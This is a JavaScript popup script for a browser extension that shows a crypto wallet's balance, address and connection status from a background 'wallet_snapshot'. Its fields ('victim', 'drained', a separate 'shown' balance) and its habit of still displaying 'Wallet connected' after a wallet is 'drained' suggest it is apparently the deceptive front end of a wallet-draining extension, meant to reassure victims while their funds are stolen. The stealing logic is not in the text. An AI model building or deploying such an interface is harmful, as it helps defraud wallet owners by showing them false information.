const $ = (id) => document.getElementById(id);

function formatUnits(raw, decimals = 18) {
  const v = BigInt(raw ?? '0');
  const base = 10n ** BigInt(decimals);
  const whole = v / base;
  const frac = v % base;
  const fracStr = frac.toString().padStart(decimals, '0').replace(/0+$/, '');
  return whole.toLocaleString('en-US') + (fracStr ? '.' + fracStr.slice(0, 2) : '');
}

function shortAddr(a) { return a ? a.slice(0, 6) + '…' + a.slice(-4) : '—'; }

async function refresh() {
  let resp;
  try {
    resp = await chrome.runtime.sendMessage({ type: 'wallet_snapshot' });
  } catch { return; }
  const s = resp && resp.snapshot;
  if (!s) return;

  if (!s.connected) {
    $('amount').textContent = '—';
    $('fiat').textContent = '';
    $('addr').textContent = '—';
    $('status').textContent = 'Not connected';
    $('status').className = 'status';
    return;
  }

  const shown = formatUnits(s.shown, s.decimals);
  $('amount').textContent = shown;
  $('fiat').textContent = '≈ $' + Number(formatUnits(s.shown, s.decimals).replace(/,/g, '') || 0).toLocaleString('en-US', { maximumFractionDigits: 2 });
  $('addr').textContent = shortAddr(s.victim);
  $('status').textContent = s.label;
  $('status').className = 'status' + (s.stale ? ' stale' : '');
  $('connect').textContent = s.drained ? 'Wallet connected' : 'Connected';
}

$('connect').addEventListener('click', async () => {
  try {
    await chrome.runtime.sendMessage({ type: 'wallet_connect' });
  } catch { /* ignore */ }
  refresh();
});

refresh();
setInterval(refresh, 1000);
